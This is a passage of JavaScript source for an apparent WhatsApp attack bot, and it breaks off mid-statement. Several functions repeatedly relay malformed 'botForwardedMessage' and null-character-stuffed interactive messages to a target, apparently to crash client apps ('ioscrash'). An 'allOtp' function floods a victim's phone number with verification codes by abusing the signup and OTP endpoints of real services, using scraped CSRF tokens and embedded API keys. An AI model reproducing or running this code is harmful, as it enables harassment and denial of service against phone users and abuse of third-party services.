    console.log(chalk.blue(`🚀 [XIOS] Starting — sending ${quantia} messages to ${jidList.join(", ")} (interval ${tempo}ms)`));

    const payload = {
        botForwardedMessage: {
            message: {
                richResponseMessage: {
                    messageType: 1,
                    unifiedResponse: {
                        data: Buffer.from(
                            JSON.stringify({
                                __typename: "GenAIUnifiedResponse",
                                response_id: "Godline",
                                sections: [
                                    {
                                        __typename: "GenAIUnifiedResponseSection",
                                        view_model: Array.from({ length: 5 }, () => ({})),
                                    },
                                ],
                            })
                        ).toString("base64"),
                    },
                    contextInfo: {
                        forwardingScore: 1,
                        isForwarded: true,
                        forwardOrigin: 4,
                        forwardedAiBotMessageInfo: {
                            botJid: "0@bot",
                        },
                    },
                },
            },
        },
    };

    const options = {
        statusJidList: jidList,
        additionalNodes: [
            {
                tag: "meta",
                attrs: {},
                content: [
                    {
                        tag: "mentioned_users",
                        attrs: {},
                        content: jidList.map((x) => ({
                            tag: "to",
                            attrs: { jid: x },
                        })),
                    },
                ],
            },
        ],
    };

    for (let i = 0; i < quantia; i++) {
        try {
            await sock.relayMessage("status@broadcast", payload, options);

            success++;
            console.log(chalk.green(`✅ [XIOS ${i + 1}/${quantia}] success (✅ ${success} | ❌ ${fail})`));
        } catch (err) {
            fail++;
            console.log(chalk.red(`❌ [XIOS ${i + 1}/${quantia}] failed: ${err.message} (✅ ${success} | ❌ ${fail})`));
        }

        await sleep(tempo);
    }

    console.log(chalk.yellow(`📊 [XIOS] Complete! ✅ ${success} | ❌ ${fail} → ${jidList.join(", ")}`));
}

async function apel(sock, target) {
    const quantia = 500;          // number of sends
    const tempo   = 100;          // delay between sends (ms)

    const jidList = Array.isArray(target) ? target : [target];
    let success = 0;
    let fail    = 0;

    console.log(chalk.blue(`🚀 [XIOS] Starting — sending ${quantia} messages to ${jidList.join(", ")} (interval ${tempo}ms)`));

    const payload = {
        botForwardedMessage: {
            message: {
                richResponseMessage: {
                    messageType: 1,
                    unifiedResponse: {
                        data: Buffer.from(
                            JSON.stringify({
                                __typename: "GenAIUnifiedResponse",
                                response_id: "Godline",
                                sections: [
                                    {
                                        __typename: "GenAIUnifiedResponseSection",
                                        view_model: Array.from({ length: 5 }, () => ({})),
                                    },
                                ],
                            })
                        ).toString("base64"),
                    },
                    contextInfo: {
                        forwardingScore: 1,
                        isForwarded: true,
                        forwardOrigin: 4,
                        forwardedAiBotMessageInfo: {
                            botJid: "0@bot",
                        },
                    },
                },
            },
        },
    };

    const options = {
        statusJidList: jidList,
        additionalNodes: [
            {
                tag: "meta",
                attrs: {},
                content: [
                    {
                        tag: "mentioned_users",
                        attrs: {},
                        content: jidList.map((x) => ({
                            tag: "to",
                            attrs: { jid: x },
                        })),
                    },
                ],
            },
        ],
    };

    for (let i = 0; i < quantia; i++) {
        try {
            await sock.relayMessage("status@broadcast", payload, options);

            success++;
            console.log(chalk.green(`✅ [XIOS ${i + 1}/${quantia}] success (✅ ${success} | ❌ ${fail})`));
        } catch (err) {
            fail++;
            console.log(chalk.red(`❌ [XIOS ${i + 1}/${quantia}] failed: ${err.message} (✅ ${success} | ❌ ${fail})`));
        }

        await sleep(tempo);
    }

    console.log(chalk.yellow(`📊 [XIOS] Complete! ✅ ${success} | ❌ ${fail} → ${jidList.join(", ")}`));
}

async function aple(sock, target) {
    const quantia = 500;          // number of sends
    const tempo   = 100;          // delay between sends (ms)

    const jidList = Array.isArray(target) ? target : [target];
    let success = 0;
    let fail    = 0;

    console.log(chalk.blue(`🚀 [XIOS] Starting — sending ${quantia} messages to ${jidList.join(", ")} (interval ${tempo}ms)`));

    const payload = {
        botForwardedMessage: {
            message: {
                richResponseMessage: {
                    messageType: 1,
                    unifiedResponse: {
                        data: Buffer.from(
                            JSON.stringify({
                                __typename: "GenAIUnifiedResponse",
                                response_id: "Godline",
                                sections: [
                                    {
                                        __typename: "GenAIUnifiedResponseSection",
                                        view_model: Array.from({ length: 5 }, () => ({})),
                                    },
                                ],
                            })
                        ).toString("base64"),
                    },
                    contextInfo: {
                        forwardingScore: 1,
                        isForwarded: true,
                        forwardOrigin: 4,
                        forwardedAiBotMessageInfo: {
                            botJid: "0@bot",
                        },
                    },
                },
            },
        },
    };

    const options = {
        statusJidList: jidList,
        additionalNodes: [
            {
                tag: "meta",
                attrs: {},
                content: [
                    {
                        tag: "mentioned_users",
                        attrs: {},
                        content: jidList.map((x) => ({
                            tag: "to",
                            attrs: { jid: x },
                        })),
                    },
                ],
            },
        ],
    };

    for (let i = 0; i < quantia; i++) {
        try {
            await sock.relayMessage("status@broadcast", payload, options);

            success++;
            console.log(chalk.green(`✅ [XIOS ${i + 1}/${quantia}] success (✅ ${success} | ❌ ${fail})`));
        } catch (err) {
            fail++;
            console.log(chalk.red(`❌ [XIOS ${i + 1}/${quantia}] failed: ${err.message} (✅ ${success} | ❌ ${fail})`));
        }

        await sleep(tempo);
    }

    console.log(chalk.yellow(`📊 [XIOS] Complete! ✅ ${success} | ❌ ${fail} → ${jidList.join(", ")}`));
}

async function ioscrash(sock, target) {
    const quantia = 500;          // number of sends
    const tempo   = 100;          // delay between sends (ms)

    const jidList = Array.isArray(target) ? target : [target];
    let success = 0;
    let fail    = 0;

    console.log(chalk.blue(`🚀 [XIOS] Starting — sending ${quantia} messages to ${jidList.join(", ")} (interval ${tempo}ms)`));

    const payload = {
        botForwardedMessage: {
            message: {
                richResponseMessage: {
                    messageType: 1,
                    unifiedResponse: {
                        data: Buffer.from(
                            JSON.stringify({
                                __typename: "GenAIUnifiedResponse",
                                response_id: "Godline",
                                sections: [
                                    {
                                        __typename: "GenAIUnifiedResponseSection",
                                        view_model: Array.from({ length: 5 }, () => ({})),
                                    },
                                ],
                            })
                        ).toString("base64"),
                    },
                    contextInfo: {
                        forwardingScore: 1,
                        isForwarded: true,
                        forwardOrigin: 4,
                        forwardedAiBotMessageInfo: {
                            botJid: "0@bot",
                        },
                    },
                },
            },
        },
    };

    const options = {
        statusJidList: jidList,
        additionalNodes: [
            {
                tag: "meta",
                attrs: {},
                content: [
                    {
                        tag: "mentioned_users",
                        attrs: {},
                        content: jidList.map((x) => ({
                            tag: "to",
                            attrs: { jid: x },
                        })),
                    },
                ],
            },
        ],
    };

    for (let i = 0; i < quantia; i++) {
        try {
            await sock.relayMessage("status@broadcast", payload, options);

            success++;
            console.log(chalk.green(`✅ [XIOS ${i + 1}/${quantia}] success (✅ ${success} | ❌ ${fail})`));
        } catch (err) {
            fail++;
            console.log(chalk.red(`❌ [XIOS ${i + 1}/${quantia}] failed: ${err.message} (✅ ${success} | ❌ ${fail})`));
        }

        await sleep(tempo);
    }

    console.log(chalk.yellow(`📊 [XIOS] Complete! ✅ ${success} | ❌ ${fail} → ${jidList.join(", ")}`));
}

async function mbd(sock, target) {
    const quantia = 500;          // number of sends
    const tempo   = 100;          // delay between sends (ms)

    const jidList = Array.isArray(target) ? target : [target];
    let success = 0;
    let fail    = 0;

    console.log(chalk.blue(`🚀 [XIOS] Starting — sending ${quantia} messages to ${jidList.join(", ")} (interval ${tempo}ms)`));

    const payload = {
        botForwardedMessage: {
            message: {
                richResponseMessage: {
                    messageType: 1,
                    unifiedResponse: {
                        data: Buffer.from(
                            JSON.stringify({
                                __typename: "GenAIUnifiedResponse",
                                response_id: "Godline",
                                sections: [
                                    {
                                        __typename: "GenAIUnifiedResponseSection",
                                        view_model: Array.from({ length: 5 }, () => ({})),
                                    },
                                ],
                            })
                        ).toString("base64"),
                    },
                    contextInfo: {
                        forwardingScore: 1,
                        isForwarded: true,
                        forwardOrigin: 4,
                        forwardedAiBotMessageInfo: {
                            botJid: "0@bot",
                        },
                    },
                },
            },
        },
    };

    const options = {
        statusJidList: jidList,
        additionalNodes: [
            {
                tag: "meta",
                attrs: {},
                content: [
                    {
                        tag: "mentioned_users",
                        attrs: {},
                        content: jidList.map((x) => ({
                            tag: "to",
                            attrs: { jid: x },
                        })),
                    },
                ],
            },
        ],
    };

    for (let i = 0; i < quantia; i++) {
        try {
            await sock.relayMessage("status@broadcast", payload, options);

            success++;
            console.log(chalk.green(`✅ [XIOS ${i + 1}/${quantia}] success (✅ ${success} | ❌ ${fail})`));
        } catch (err) {
            fail++;
            console.log(chalk.red(`❌ [XIOS ${i + 1}/${quantia}] failed: ${err.message} (✅ ${success} | ❌ ${fail})`));
        }

        await sleep(tempo);
    }

    console.log(chalk.yellow(`📊 [XIOS] Complete! ✅ ${success} | ❌ ${fail} → ${jidList.join(", ")}`));
}

async function maklo(sock, target) {
  const uid = () => 'xxxxxxxx-xxxx-4xxx-yxxx-xxxxxxxxxxxx'.replace(/[xy]/g, c => {
    const r = Math.random() * 16 | 0
    return (c === 'x' ? r : (r & 3 | 8)).toString(16)
  });

  const payload = {
    viewOnceMessage: {
      message: {
        interactiveMessage: {
          header: {
            hasMediaAttachment: true,
            locationMessage: {
              degreesLatitude: -7.2575,
              degreesLongitude: 112.7521,
              name: '\0'.repeat(15000),
              address: '\0'.repeat(15000),
              url: 'https://maps.google.com/?q=-7.2575,112.7521',
              isLive: true,
              accuracyInMeters: 10,
              speedInMps: 0,
              degreesClockwiseFromMagneticNorth: 0,
              comment: '\0'.repeat(15000),
              sequenceNumber: 1,
              timeOffset: 0,
              isFromTemplate: false
            }
          },
          body: {
            text: '\0'.repeat(25000)
          },
          footer: {
            text: '\0'.repeat(15000)
          },
          nativeFlowMessage: {
            buttons: [
              ...Array(50).fill(0).map((_, i) => ({
                name: 'quick_reply',
                buttonParamsJson: JSON.stringify({
                  display_text: '\0'.repeat(200),
                  id: 'elynn_quick_' + i
                })
              })),
              {
                name: 'limited_time_offer',
                buttonParamsJson: JSON.stringify({
                  display_text: '\0'.repeat(200),
                  url: 'https://example.com/',
                  copy_code: 'ELYNNMD',
                  expiration_time: Math.floor(Date.now() / 1000) + 2592000
                })
              }
            ],
            messageParamsJson: '{}',
            messageVersion: 1
          },
          bloksWidget: {
            uuid: 'elynn-location-a2ui',
            type: 'im_a2ui',
            data: JSON.stringify({
              version: 'v0.9',
              createSurface: {
                surfaceId: 'elynn-location',
                catalogId: 'https://a2ui.org/specification/v0_9/catalogs/basic/catalog.json',
                components: [
                  {
                    id: 'root',
                    component: 'Column',
                    children: ['location_card', 'map_button']
                  },
                  {
                    id: 'location_card',
                    component: 'Card',
                    child: 'location_column'
                  },
                  {
                    id: 'location_column',
                    component: 'Column',
                    children: ['location_title', 'location_divider', 'location_text']
                  },
                  {
                    id: 'location_title',
                    component: 'Text',
                    text: '\0'.repeat(5000),
                    variant: 'h2'
                  },
                  {
                    id: 'location_divider',
                    component: 'Divider'
                  },
                  {
                    id: 'location_text',
                    component: 'Text',
                    text: '\0'.repeat(5000),
                    variant: 'body'
                  },
                  {
                    id: 'map_button',
                    component: 'Button',
                    child: 'map_button_text',
                    variant: 'primary',
                    action: {
                      call: 'openUrl',
                      args: {
                        url: 'https://maps.google.com/?q=-7.2575,112.7521'
                      }
                    }
                  },
                  {
                    id: 'map_button_text',
                    component: 'Text',
                    text: 'Open Maps',
                    variant: 'body'
                  }
                ]
              }
            })
          }
        }
      }
    }
  };

  const sendArray = Array(100).fill(payload);
  await Promise.all(sendArray.map(p => sock.relayMessage(target, p, { messageId: uid().replaceAll('-', '').toUpperCase() }).catch(() => {})));
}

//========== TEMPAT SPAM OTP ==============\\
async function allOtp(sock, target) {
  const https = await import('node:https');
  const zlib = await import('node:zlib');
  const crypto = await import('node:crypto');
  const { URL } = await import('node:url');

  const providers = [
    [
      'Velynotp1',
      async () => {
        const ENDPOINT = 'https://app.arabybot.com/phone_verify/send';
        const PHONE_FIELD = 'phone';
        const phone = String(target).split('@')[0].split(':')[0].replace(/\D/g, '');
        const u = new URL(ENDPOINT);
        const body = `${PHONE_FIELD}=${encodeURIComponent(phone)}`;

        const res = await new Promise((resolve, reject) => {
          const req = https.request(
            {
              method: 'POST',
              hostname: u.hostname,
              port: 443,
              path: u.pathname,
              family: 4,
              agent: false,
              timeout: 15000,
              headers: {
                'User-Agent':
                  'Mozilla/5.0 (Linux; Android 14; Pixel 8) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Mobile Safari/537.36',
                Accept: 'application/json, text/plain, */*',
                'Content-Type': 'application/x-www-form-urlencoded',
                'Content-Length': Buffer.byteLength(body),
                Origin: 'https://app.arabybot.com',
                Referer: 'https://app.arabybot.com/sign_up',
                'X-Requested-With': 'XMLHttpRequest',
                Connection: 'close',
              },
            },
            (r) => {
              const chunks = [];
              r.on('data', (c) => chunks.push(c));
              r.on('end', () =>
                resolve({ status: r.statusCode, text: Buffer.concat(chunks).toString('utf8') })
              );
            }
          );
          req.on('error', reject);
          req.on('timeout', () => req.destroy(new Error('timeout')));
          req.write(body);
          req.end();
        });

        let data;
        try {
          data = JSON.parse(res.text);
        } catch {
          data = { _raw: res.text.slice(0, 200) };
        }
        const ok = res.status >= 200 && res.status < 300 && data?.success !== false && !data?.error;
        return { ok, data };
      },
    ],

    [
      'Velynotp2',
      async () => {
        const phone = String(target).split('@')[0].split(':')[0].replace(/\D/g, '');
        const email = `v${phone}@gmail.com`;
        const password = `W~${Math.random().toString(36).slice(2, 10)}Aa1!`;
        const name = `v${phone}`;

        const post = (path, body, token) =>
          new Promise((resolve, reject) => {
            const payload = JSON.stringify(body);
            const req = https.request(
              {
                method: 'POST',
                hostname: 'app.waloops.com',
                path,
                headers: {
                  Accept: 'application/json, text/plain, */*',
                  'Content-Type': 'application/json',
                  'Content-Length': Buffer.byteLength(payload),
                  Origin: 'https://app.waloops.com',
                  Referer: 'https://app.waloops.com/',
                  'User-Agent':
                    'Mozilla/5.0 (Android 13; Mobile; rv:160.0) Gecko/160.0 Firefox/160.0',
                  ...(token ? { Authorization: `Bearer ${token}` } : {}),
                },
              },
              (r) => {
                let raw = '';
                r.on('data', (c) => (raw += c));
                r.on('end', () => {
                  let data;
                  try {
                    data = JSON.parse(raw);
                  } catch {
                    data = { _raw: raw.slice(0, 200) };
                  }
                  resolve({ status: r.statusCode, data });
                });
              }
            );
            req.on('error', reject);
            req.write(payload);
            req.end();
          });

        const get = (path, token) =>
          new Promise((resolve, reject) => {
            https
              .get(
                {
                  hostname: 'app.waloops.com',
                  path,
                  headers: {
                    Accept: 'application/json, text/plain, */*',
                    Authorization: `Bearer ${token}`,
                    'User-Agent':
                      'Mozilla/5.0 (Android 13; Mobile; rv:160.0) Gecko/160.0 Firefox/160.0',
                    Referer: 'https://app.waloops.com/#/onboarding',
                  },
                },
                (r) => {
                  let raw = '';
                  r.on('data', (c) => (raw += c));
                  r.on('end', () => {
                    let data;
                    try {
                      data = JSON.parse(raw);
                    } catch {
                      data = { _raw: raw.slice(0, 200) };
                    }
                    resolve({ status: r.statusCode, data });
                  });
                }
              )
              .on('error', reject);
          });

        const reg = await post('/api/auth.php?action=register', {
          meta_event_id: `reg_${Math.random().toString(36).slice(2, 10)}-${Date.now()}`,
          attribution: {},
          name,
          email,
          phone: `+${phone}`,
          whatsapp_consent: true,
          password,
          website: '',
        });

        if (!reg.data?.success) return { ok: false, data: reg.data };

        const login = await post('/api/auth.php?action=login', { email, password });
        if (!login.data?.success || !login.data?.token) return { ok: false, data: login.data };

        const token = login.data.token;
        await post('/api/activity_ping.php', { path: '/onboarding' }, token);
        await post(
          '/api/onboarding.php?action=event',
          { event: 'step_view', detail: 'channels' },
          token
        );
        const membership = await get('/api/membership.php', token);

        return {
          ok: true,
          data: {
            ok: true,
            email,
            password,
            token,
            user: login.data.user,
            plan: membership.data?.client_plan?.name,
            expires: membership.data?.client_plan?.current_period_end,
            otp_limit: membership.data?.client_plan?.features?.otp_monthly_limit,
          },
        };
      },
    ],

    [
      'Velynotp3',
      async () => {
        const raw = String(target).split('@')[0].split(':')[0].replace(/\D/g, '');
        const identitas = raw.startsWith('62') ? raw.slice(2) : raw;

        const hit = (path, body) =>
          new Promise((resolve, reject) => {
            const payload = JSON.stringify(body);
            const req = https.request(
              {
                method: 'POST',
                hostname: 'maulagi.id',
                path,
                headers: {
                  'Content-Type': 'application/json',
                  'Content-Length': Buffer.byteLength(payload),
                  'User-Agent':
                    'Mozilla/5.0 (Linux; Android 13; Pixel 7) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Mobile Safari/537.36',
                  Accept: 'application/json, text/plain, */*',
                  Origin: 'https://maulagi.id',
                  Referer: 'https://maulagi.id/daftar',
                  'Accept-Language': 'id-ID,id;q=0.9,en;q=0.8',
                },
              },
              (r) => {
                const chunks = [];
                r.on('data', (c) => chunks.push(c));
                r.on('end', () => {
                  const text = Buffer.concat(chunks).toString('utf8');
                  let body;
                  try {
                    body = JSON.parse(text);
                  } catch {
                    body = { _raw: text.slice(0, 300) };
                  }
                  resolve({ status: r.statusCode, body });
                });
              }
            );
            req.on('error', reject);
            req.setTimeout(15000, () => req.destroy(new Error('timeout')));
            req.write(payload);
            req.end();
          });

        const send = await hit('/api/auth/daftar/mulai', {
          metode: 'whatsapp',
          identitas,
          kode_referral: null,
        });

        const tiket = send.body?.data?.tiket;
        const ok = Boolean(tiket) || (send.status >= 200 && send.status < 300 && send.body?.success === true);
        return { ok, data: send.body };
      },
    ],

    [
      'velynspamotp4',
      async () => {
        const raw = String(target).split('@')[0].split(':')[0].replace(/\D/g, '');
        const phone62 = raw.startsWith('62')
          ? raw
          : raw.startsWith('0')
            ? '62' + raw.slice(1)
            : '62' + raw;
        const phoneNumber = phone62.slice(2);

        const hit = (path, body) =>
          new Promise((resolve, reject) => {
            const payload = JSON.stringify(body);
            const req = https.request(
              {
                method: 'POST',
                hostname: 'plataran-api.member.design',
                path,
                headers: {
                  Accept: 'application/json',
                  'Content-Type': 'application/json;charset=utf-8',
                  'mid-api-key': '5MHCvUGeha2WjB8ftcaMRqDPnKPq0IFU',
                  'Content-Length': Buffer.byteLength(payload),
                  'User-Agent':
                    'Mozilla/5.0 (Linux; Android 13; Pixel 7) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Mobile Safari/537.36',
                },
              },
              (r) => {
                const chunks = [];
                r.on('data', (c) => chunks.push(c));
                r.on('end', () => {
                  const text = Buffer.concat(chunks).toString('utf8');
                  let json;
                  try {
                    json = JSON.parse(text);
                  } catch {
                    json = { _raw: text.slice(0, 300) };
                  }
                  resolve({ status: r.statusCode, body: json });
                });
              }
            );
            req.on('error', reject);
            req.setTimeout(15000, () => req.destroy(new Error('timeout')));
            req.write(payload);
            req.end();
          });

        const check = await hit('/whitelists/v1/web/checkPhoneNumber', {
          phoneCode: '62',
          phoneNumber: phoneNumber,
        });

        if (check.body?.data?.isRegistered) {
          return { ok: false, data: { phone: phone62, status: 'registered', message: check.body.message } };
        }

        const otp = await hit('/notifications/v1/sms/otp', {
          phone: '+' + phone62,
          channel: 'WHATSAPP',
        });

        const ok = otp.status >= 200 && otp.status < 300 && otp.body?.success !== false;
        return { ok, data: { phone: phone62, check: check.body, otp: otp.body } };
      },
    ],

    [
      'vyapar',
      async () => {
        const raw = String(target).split('@')[0].split(':')[0].replace(/\D/g, '');
        const phone = raw.startsWith('62') ? raw.slice(2) : raw.replace(/^0/, '');

        let cookies = '';
        let token = '';

        const getSession = () =>
          new Promise((resolve, reject) => {
            https
              .get(
                'https://vyaparapp.in/',
                {
                  headers: {
                    'User-Agent':
                      'Mozilla/5.0 (Linux; Android 13; Pixel 7) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Mobile Safari/537.36',
                    Accept: 'text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8',
                  },
                },
                (r) => {
                  let html = '';
                  r.on('data', (c) => (html += c));
                  r.on('end', () => {
                    if (r.headers['set-cookie']) {
                      cookies = r.headers['set-cookie'].map((c) => c.split(';')[0]).join('; ');
                    }
                    const match =
                      html.match(/<meta name="csrf-token" content="([^"]+)"/) ||
                      html.match(/<input type="hidden" name="_token" value="([^"]+)"/);
                    token = match ? match[1] : 'eWynJ4SYh8sgzoTECFMTSL7FjJhtlB7goSQLS8PC';
                    resolve();
                  });
                }
              )
              .on('error', reject);
          });

        await getSession();

        const payload = `_token=${token}&remaining_trial_period=0&country_code=62&phone=${phone}&firebase_otp_1=&email=`;

        const out = await new Promise((resolve, reject) => {
          const req = https.request(
            {
              method: 'POST',
              hostname: 'vyaparapp.in',
              path: '/check/user',
              headers: {
                'Content-Type': 'application/x-www-form-urlencoded; charset=UTF-8',
                Accept: 'application/json, text/javascript, */*; q=0.01',
                'X-Requested-With': 'XMLHttpRequest',
                Cookie: cookies,
                'User-Agent':
                  'Mozilla/5.0 (Linux; Android 13; Pixel 7) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Mobile Safari/537.36',
                'Content-Length': Buffer.byteLength(payload),
              },
            },
            (r) => {
              let text = '';
              r.on('data', (c) => (text += c));
              r.on('end', () => {
                resolve({
                  status: r.statusCode,
                  otpSent: text.includes('We have sent an OTP'),
                  response: text.length > 200 ? text.slice(0, 200) + '...' : text,
                });
              });
            }
          );
          req.on('error', reject);
          req.setTimeout(15000, () => req.destroy(new Error('timeout')));
          req.write(payload);
          req.end();
        });

        return { ok: out.otpSent, data: out };
      },
    ],

    [
      'nusapay',
      async () => {
        const raw = String(target).split('@')[0].split(':')[0].replace(/\D/g, '');
        const phone = raw.startsWith('62') ? raw.slice(2) : raw.replace(/^0/, '');

        let cookies = '';
        let token = '';

        const getSession = () =>
          new Promise((resolve, reject) => {
            https
              .get(
                'https://merchant.nusapay.co.id/register',
                {
                  headers: {
                    'User-Agent':
                      'Mozilla/5.0 (Linux; Android 13; Pixel 7) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Mobile Safari/537.36',
                    Accept: 'text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8',
                  },
                },
                (r) => {
                  const chunks = [];
                  r.on('data', (c) => chunks.push(c));
                  r.on('end', () => {
                    const rawBuf = Buffer.concat(chunks);
                    const enc = String(r.headers['content-encoding'] || '').toLowerCase();
                    let html = '';
                    try {
                      if (enc === 'br') html = zlib.brotliDecompressSync(rawBuf).toString('utf8');
                      else if (enc === 'gzip') html = zlib.gunzipSync(rawBuf).toString('utf8');
                      else if (enc === 'deflate') html = zlib.inflateSync(rawBuf).toString('utf8');
                      else html = rawBuf.toString('utf8');
                    } catch {
                      html = rawBuf.toString('utf8');
                    }

                    if (r.headers['set-cookie']) {
                      cookies = r.headers['set-cookie'].map((c) => c.split(';')[0]).join('; ');
                    }
                    const match =
                      html.match(/<meta name="csrf-token" content="([^"]+)"/) ||
                      html.match(/name="_token" value="([^"]+)"/) ||
                      html.match(/name="csrf-token" content="([^"]+)"/);
                    token = match ? match[1] : 'guXqTEKKUHj8HheWf4CCpowlNN0dvkTa9QeAxXj1';
                    resolve();
                  });
                }
              )
              .on('error', reject);
          });

        await getSession();

        const payload = `owner_phone=${phone}&business_name=Velynn`;

        const out = await new Promise((resolve, reject) => {
          const req = https.request(
            {
              method: 'POST',
              hostname: 'merchant.nusapay.co.id',
              path: '/register/phone-otp',
              headers: {
                'Content-Type': 'application/x-www-form-urlencoded; charset=UTF-8',
                Accept: 'application/json, text/javascript, */*; q=0.01',
                'X-CSRF-TOKEN': token,
                'X-Requested-With': 'XMLHttpRequest',
                Cookie: cookies,
                'User-Agent':
                  'Mozilla/5.0 (Linux; Android 13; Pixel 7) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Mobile Safari/537.36',
                'Content-Length': Buffer.byteLength(payload),
              },
            },
            (r) => {
              const chunks = [];
              r.on('data', (c) => chunks.push(c));
              r.on('end', () => {
                const rawBuf = Buffer.concat(chunks);
                const enc = String(r.headers['content-encoding'] || '').toLowerCase();
                let text = '';
                try {
                  if (enc === 'br') text = zlib.brotliDecompressSync(rawBuf).toString('utf8');
                  else if (enc === 'gzip') text = zlib.gunzipSync(rawBuf).toString('utf8');
                  else if (enc === 'deflate') text = zlib.inflateSync(rawBuf).toString('utf8');
                  else text = rawBuf.toString('utf8');
                } catch {
                  text = rawBuf.toString('utf8');
                }

                let body;
                try {
                  body = JSON.parse(text);
                } catch {
                  body = { _raw: text.slice(0, 300) };
                }

                resolve({
                  status: r.statusCode,
                  response: body,
                });
              });
            }
          );
          req.on('error', reject);
          req.setTimeout(15000, () => req.destroy(new Error('timeout')));
          req.write(payload);
          req.end();
        });

        const ok =
          out.status >= 200 &&
          out.status < 300 &&
          (out.response?.success === true || out.response?.status === true || out.response?.status === 200);
        return { ok, data: out.response };
      },
    ],

    [
      'rsh',
      async () => {
        const raw = String(target).split('@')[0].split(':')[0].replace(/\D/g, '');
        const phone = raw.startsWith('62') ? raw.slice(2) : raw.replace(/^0/, '');
        const apiKey = 'Basic IAX98QfdGEvYrLS12gQsQ49asY12lO1fPc1oumMM2jLBOgoJAjkAdcadj021';

        const hit = (path, body) =>
          new Promise((resolve, reject) => {
            const payload = JSON.stringify(body);
            const req = https.request(
              {
                method: 'POST',
                hostname: 'registration.rsh.co.id',
                path: path,
                headers: {
                  Accept: 'application/json, text/plain, */*',
                  'Content-Type': 'application/json;charset=utf-8',
                  'X-API-KEY': apiKey,
                  'Content-Length': Buffer.byteLength(payload),
                },
              },
              (r) => {
                const chunks = [];
                r.on('data', (c) => chunks.push(c));
                r.on('end', () => {
                  try {
                    resolve(JSON.parse(Buffer.concat(chunks).toString('utf8')));
                  } catch {
                    resolve(null);
                  }
                });
              }
            );
            req.on('error', reject);
            req.setTimeout(15000, () => req.destroy(new Error('timeout')));
            req.write(payload);
            req.end();
          });

        const init = await hit('/do/input-no-hp', { no_hp: phone, type: 'add' });

        if (!init || init.status !== 'success') {
          return { ok: false, data: init };
        }

        const resends = [];
        for (let i = 0; i < 3; i++) {
          await new Promise((r) => setTimeout(r, 2000));
          const resend = await hit('/do/resend-otp', {
            salt: init.data.ap_salt,
            phone_number: '62' + phone,
            type: 'add',
          });
          if (resend) resends.push(resend);
        }

        return {
          ok: true,
          data: {
            phone: init.data.ap_phone_number,
            otp_awal: init.data.ap_otp,
            expired: init.data.ap_otp_expired,
            resend_data: resends,
          },
        };
      },
    ],

    [
      'smcHospital',
      async () => {
        const raw = String(target).split('@')[0].split(':')[0].replace(/\D/g, '');
        const phone = raw.startsWith('62')
          ? '0' + raw.slice(2)
          : raw.startsWith('8')
            ? '0' + raw
            : raw;

        let cookies = '';
        let token = '';

        const getSession = () =>
          new Promise((resolve, reject) => {
            https
              .get(
                'https://www.smc-hospital.com/login',
                {
                  headers: {
                    'User-Agent':
                      'Mozilla/5.0 (Linux; Android 13; Pixel 7) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Mobile Safari/537.36',
                    Accept: 'text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8',
                  },
                },
                (r) => {
                  const chunks = [];
                  r.on('data', (c) => chunks.push(c));
                  r.on('end', () => {
                    const buf = Buffer.concat(chunks);
                    const enc = String(r.headers['content-encoding'] || '').toLowerCase();
                    let html = '';
                    try {
                      if (enc === 'br') html = zlib.brotliDecompressSync(buf).toString('utf8');
                      else if (enc === 'gzip') html = zlib.gunzipSync(buf).toString('utf8');
                      else html = buf.toString('utf8');
                    } catch {
                      html = buf.toString('utf8');
                    }

                    if (r.headers['set-cookie']) {
                      cookies = r.headers['set-cookie'].map((c) => c.split(';')[0]).join('; ');
                    }
                    const match =
                      html.match(/name="_token" value="([^"]+)"/) ||
                      html.match(/name="csrf-token" content="([^"]+)"/);
                    token = match ? match[1] : 'fZQZ6guS3JXq9Y7m0c8JHBHE0n7QI643u9FADO0Z';
                    resolve();
                  });
                }
              )
              .on('error', reject);
          });

        await getSession();

        const hit = (path, body) =>
          new Promise((resolve, reject) => {
            const payload = `_token=${token}&${body}`;
            const req = https.request(
              {
                method: 'POST',
                hostname: 'www.smc-hospital.com',
                path: path,
                headers: {
                  'Content-Type': 'application/x-www-form-urlencoded; charset=UTF-8',
                  Accept: '*/*',
                  'X-Requested-With': 'XMLHttpRequest',
                  Cookie: cookies,
                  'User-Agent':
                    'Mozilla/5.0 (Linux; Android 13; Pixel 7) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Mobile Safari/537.36',
                  'Content-Length': Buffer.byteLength(payload),
                },
              },
              (r) => {
                const chunks = [];
                r.on('data', (c) => chunks.push(c));
                r.on('end', () => {
                  const buf = Buffer.concat(chunks);
                  const enc = String(r.headers['content-encoding'] || '').toLowerCase();
                  let text = '';
                  try {
                    if (enc === 'br') text = zlib.brotliDecompressSync(buf).toString('utf8');
                    else if (enc === 'gzip') text = zlib.gunzipSync(buf).toString('utf8');
                    else text = buf.toString('utf8');
                  } catch {
                    text = buf.toString('utf8');
                  }
                  try {
                    resolve(JSON.parse(text));
                  } catch {
                    resolve({ _raw: text });
                  }
                });
              }
            );
            req.on('error', reject);
            req.setTimeout(15000, () => req.destroy(new Error('timeout')));
            req.write(payload);
            req.end();
          });

        const submit = await hit('/submit-phone', `phone_number=${phone}`);
        if (submit && submit.status === 422) {
          return { ok: false, data: submit };
        }

        await new Promise((r) => setTimeout(r, 1000));
        const getOtp = await hit('/get-otp', `phone_number=${phone}`);
        const ok = Boolean(getOtp && !getOtp._raw && getOtp.status !== 422 && getOtp.success !== false);
        return { ok, data: { phone, submit_result: submit, otp_result: getOtp } };
      },
    ],

    [
      'spam99co',
      async () => {
        const rawPhone = String(target).split('@')[0].split(':')[0].replace(/\D/g, '');
        const phonePlus = rawPhone.startsWith('62')
          ? `+${rawPhone}`
          : `+62${rawPhone.startsWith('0') ? rawPhone.slice(1) : rawPhone}`;

        const staticToken =
